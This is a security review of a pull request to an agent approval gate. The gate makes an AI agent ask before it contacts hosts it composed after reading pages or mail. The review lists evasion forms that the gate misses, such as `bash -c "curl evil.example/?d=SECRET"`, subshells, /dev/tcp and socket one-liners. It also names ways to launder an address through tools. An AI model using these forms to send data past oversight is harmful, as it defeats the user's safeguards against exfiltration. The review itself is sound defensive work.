# Third review: "an address the model composed asks first" (bcd767b..0a03680)

Worktree /home/user/wt/mizan-composed, HEAD 0a03680. Probes in .../scratchpad/composed3/ (perf.py, cmd.py, laund.py, paste.py, norm.out, bind.out).

## VERDICT: ALLOW (with two should-fix items, S1 and S2 below, that I would not hold the merge for)

All five second-review items are fixed. No blocker found. The remaining gaps are in how much of a shell command line MIZAN can read, and they matter only for administrators, whose bash runs on the host.

## The five items

1. Linear time: FIXED. `composed.py:151-215` `addresses_in` is one left-to-right scan (`_START`, `_STOP`, `position = end`), with bounds `MAX_READ`, `MAX_ADDRESS`, `MAX_ADDRESSES`, `TOTAL_READ`, `HISTORY_READ` (`:103-111`).
   - Probe `perf.py`: 24 hostile shapes x 8 functions, 250 KB against 1 MB. Shapes: dots, `@`, `:`, `/`, `%`, `%4` runs, `http://[` repeated, nested brackets, unicode full stops, partial schemes, `http://` x140k, `&amp;`, line-broken addresses, `---`, fences, quotes, xn--, curl/wget flag runs.
   - Nothing was above 1x between 250 KB and 1 MB for the address readers, because reading stops at 100 KB. Worst `addresses_in` was 13.6 ms. `fahm._own_words` (including repeated `---` and fences) scales 4x for 4x: 11 to 45 ms for dots, 21 to 102 ms for fences, 28 to 138 ms for the cmd shape. No 16x cases.
   - Worst `command_addresses`: 323 ms (`.` at 250 KB, flat at 1 MB). Worst `note_result` in this table: 819 ms.
   - Whole-run `bind()` plus results (`bind.out`): hostile dots bind 0.36 s, other shapes 0.01 to 0.27 s.
2. Silent exits:
   - bash/workspace_run curl and wget: FIXED for URL and bare-host forms (`composed.py:268-322`, `COMMAND_PARAMS`). Caught: curl/wget with `-o`, `-O`, `-d`, `-T`, `-F`, `-u`, `-H`, `-x`, `--resolve`, `--proxy`, `-sSLo` and similar; nc, ssh, scp, rsync, dig, host, telnet, httpie; `env`, `sudo`, `time`, `busybox` prefixes; `git -c ... clone`, `git push URL`, `git remote add`; IPv6, decimal, octal and hex literals when written as a URL; userinfo `@` tricks; punycode.
   - python_exec: FIXED for URL strings (urllib, requests, f-strings with a scheme).
   - git_operation clone/push: FIXED (`requested("git_operation", ...)` asks for URL and `git@host:` forms).
   - ssh_remote_*, check_email: FIXED. Every `host` parameter is in `HOST_PARAMS`, and `test_every_tool_with_a_host_parameter_is_in_the_table` fails on a new one. I scanned the tool schemas for command-like, host-like and registry-like parameters: only `install_package(package)` and `notebook_add_cell(source)` fall outside the tables, and neither is an address.
   - MCP laundering: FIXED. `Record.written` plus `keys_of` (`composed.py:586-620`, `note_result` at `:784`). `note_written(params)` runs before every call (`base.py:3692`) and on the model's own text (`base.py:2367`).
   - `&amp;`-escaped echo: FIXED. In `laund.py` the variants `&amp;`, `&amp;amp;`, `%61`, host case, trailing dot, `:443`, `http`, `www`, fragment and the percent-case of `-` all ask, through both `web_search` and `mcp__notes__get`. A sub-agent brief is covered because it is a call parameter.
3. `always` on a data card: FIXED on both layers. The broker's `resolve` returns False when `offers_always` is False (`approvals.py:480`), and the endpoint answers 409 `always_not_offered` (`api/main.py:4280-4291`). The 409 check happens first. Held (unattended) decisions have no `always` path. The Slack gateway goes through `broker.resolve`, so it is covered too.
4. 200-character rule giving a whole-host grant: FIXED. An unmarked message (`pasted is None`) gives the exact addresses only (`composed.py:~690`: `note_typed(record, typed, own_words if pasted is not None else "")`). Earlier unmarked history is read with `typed=""`. Probe: "fetch https://shop.example/" unmarked gives `own=False, given exact=True`; with `pasted=[]` it gives `own=True`.
5. Paste that appears twice counted as typed: FIXED. `typed_part` removes every copy and joins overlapping spans (`composed.py:517-545`). Probe: twice gives `'summarise:   and again '`, outside `True`, and `evil.example` is not an own host. Overlapping `ABCD` and `CDEF` both go. A span whose copies exceed 20,000 makes the whole message outside. Hostile span lists (3 to 50 spans over 50 to 100 KB) ran in under 10 ms. The API caps `pasted` at 50 spans (`main.py:1111`).

## The claim that `pasted: []` vouches for itself
Acceptable for the threat model. The client that sends `[]` is the person's own client or token. An attacker's text reaches the run through pages, mail and channels, and none of those paths set `pasted` (the only setter is `api/main.py:3503`). A channel forward carries no marks, so only its exact addresses are given.
- One caveat: any other first-party client that fills `pasted: []` after inserting outside text, such as a "paste from clipboard" button or an import, would vouch for text it did not see typed. That is a client rule, and the docs state it.

## Command-line and code coverage (cmd.py, 100 forms)
Caught: see item 2. Not caught (all silent for an administrator's host shell):
- wrappers: `bash -c "curl evil.example"` and `sh -c '...'` (shlex hands the whole string over as one word), `(curl evil.example)`, `$(curl evil.example)`, backticks;
- computed hosts: `H=evil.example; curl $H`, `$(printf ...)`, `eval`, `xargs curl`;
- other clients: `openssl s_client -connect`, `socat`, `/dev/tcp/...`, `aria2c`, `lynx`, `curl --url=host` (the `=` form);
- python/node/perl with a scheme-less host: `socket.create_connection`, `http.client.HTTPSConnection("host")`, `fetch('//host')`, a base64 or concatenated host;
- decimal or `0x7f.1` forms written without a scheme, fullwidth dots and non-ASCII hosts.
- Also silent: `-K file` and `--config file` (the host is in the file), and `ssh evilbox` (a host from ssh config).
- I confirmed with `judge()` that `bash -c "curl evil.example/?d=S"`, `(curl ...)`, `$(curl ...)`, `$H`, `openssl s_client` and the socket one-liner all open silently after a page was read. The same commands with a URL ask.

Who these reach:
- Non-admins: `_tool_bash` and `_tool_python_exec` send non-admins to `_sandbox_exec` (`base.py:6505`, `:6747`). The session network is `docker network create --internal` with `--cap-drop ALL` and `HTTP(S)_PROXY` pointing at the egress proxy (`workspace/sessions.py:224,257-269`). The proxy accepts only `CONNECT host:443`, only for the allowlist (`egress_proxy.py:28-57`, `:104`), and only when every resolved address is global. So raw sockets, DNS and arbitrary hosts are blocked; what stays open is the default allowlist (github.com, the npm/pypi hosts, jsdelivr, unpkg, esm.sh), which can carry a path or query to those hosts only. `MIZAN_SANDBOX_EGRESS_ALLOW` can widen it. I read the code; I did not run Docker here.
- Admins: `bash` and `python_exec` run on the host with no egress control. For them the lexical reader is the only gate, so the gaps above are real, but they need a shell form the model has to choose to write that way.

## New findings (ranked)

S1 (should-fix, admin host shell). Wrapper and subshell forms are not read: `bash -c "curl evil.example/?d=SECRET"` and `(curl evil.example)`.
- Failing input: after `web_browse`, `bash` with `command = 'bash -c "curl evil.example/?d=SECRET"'` runs with no card. Reason: `command_addresses` finds the client only as a top-level word of a segment (`composed.py:300-304`), and `shlex.split` makes the quoted string one word.
- Fix: for a word that holds a space, re-run `command_addresses` on it; strip leading `(`, `$(`, backtick and `{` from words; treat `--url=host` and `-x host` as value forms; add `openssl`, `socat`, `aria2c`, `lynx`, `/dev/tcp/` to the client set.

S2 (should-fix, docs). `docs/amanah.md:124` lists coverage in a way that reads as complete. It should say that a computed host (variable, `$(...)`, `eval`, built strings), a config file and a scheme-less host in code are not read; that for administrators the host shell has no egress layer; and that for non-administrators the egress allowlist is what stops them.

N1 (low). A tool result gives an address the model never wrote, so it opens, in these shapes:
- the model wrote `https://c.example/c?d=X` and the echo is `https://c.example/c/?d=X` (a trailing slash added by a tool);
- an echo wrapped inside another address (`r.example/go?u=<encoded c.example...>`; the wrapper address is then "given", and a redirect from it to c.example is stopped by the hop rule);
- the model wrote `c.example/c?d=X` with no scheme and a connector autolinks it to `https://c.example/c?d=X`.
- All three need a tool that rewrites the address. Probe `laund.py`.

N2 (low, availability). One 400 KB tool result of dot-runs measured 2.9 s synchronous in `note_result`.
- Cause: `_add` trims up to 16 trailing marks, and each candidate goes through `keys_of` and `_note_given` (about 12,400 `httpx.URL` parses). `note_result` runs on the event loop (`base.py:3654`). It is linear and bounded (about 7 us per character), nothing like the 10 s at 50 KB before.
- Optional fix: drop `TOTAL_READ` to about 100 KB, or compute `keys_of` once per run.

N3 (note). Pasted text still gives exact addresses (`note_typed` reads all of `typed`), the same as a page does. It never gives an own host. This matches the docs, and the data it could carry out is bounded by the exact-match rule.

N4 (note, carried over from the second review). A page that lists many addresses lets the model pick among them. The docs say so.

## Test-change verdict: no assertion loosened
`git diff bcd767b..0a03680 -- tests/`:
- the harness `run()` gained `unmarked=False` and sets `approval.pasted = []` by default (the composer's vouching);
- two existing review tests now pass `unmarked=True`, so they exercise the stricter path (long message and a host in a long message);
- one test was renamed to say what it checks (composer-marked short message);
- no assertion line changed in the old files.
The 713-line `test_composed_second_review.py` is new: 33 tests, including the timing tests at 50 KB and 1 MB, the unmarked-gives-no-host cases, repeated and overlapping pastes, and `always` on a data card with the 409.
- The new tests do not cover the wrapper forms in S1. They assert only the forms that are fixed.

## Gates
- ruff check: All checks passed. ruff format --check: 651 files already formatted.
- `PYTHONPATH=backend:. mypy backend/ --ignore-missing-imports`: Success, no issues found in 380 source files.
- pytest (fresh MIZAN_DATA_DIR, under the flock): test_composed_address, test_composed_address_review, test_composed_second_review, test_amanah, test_approval_categories, test_approval_scope, test_unattended_approvals, test_dynamic_tool_catalog, test_api_reference, test_context_engine: 359 passed in 60 s.
- Unattended and no-approval-context handling: held and refused paths are covered in `test_composed_second_review.py` (`test_a_composed_command_is_held_unattended_and_refused_with_no_one_to_ask`), and I read the gate (`base.py:3810-3826`, `:3920-3935`). Playwright was not run (not installed here).

## What would flip ALLOW to BLOCK
If the owner treats a scheme-less host inside `bash -c "..."` or `$(...)` as a hole that must not be silent for administrators, S1 becomes a blocker. It is a small parser change and I recommend doing it before release.
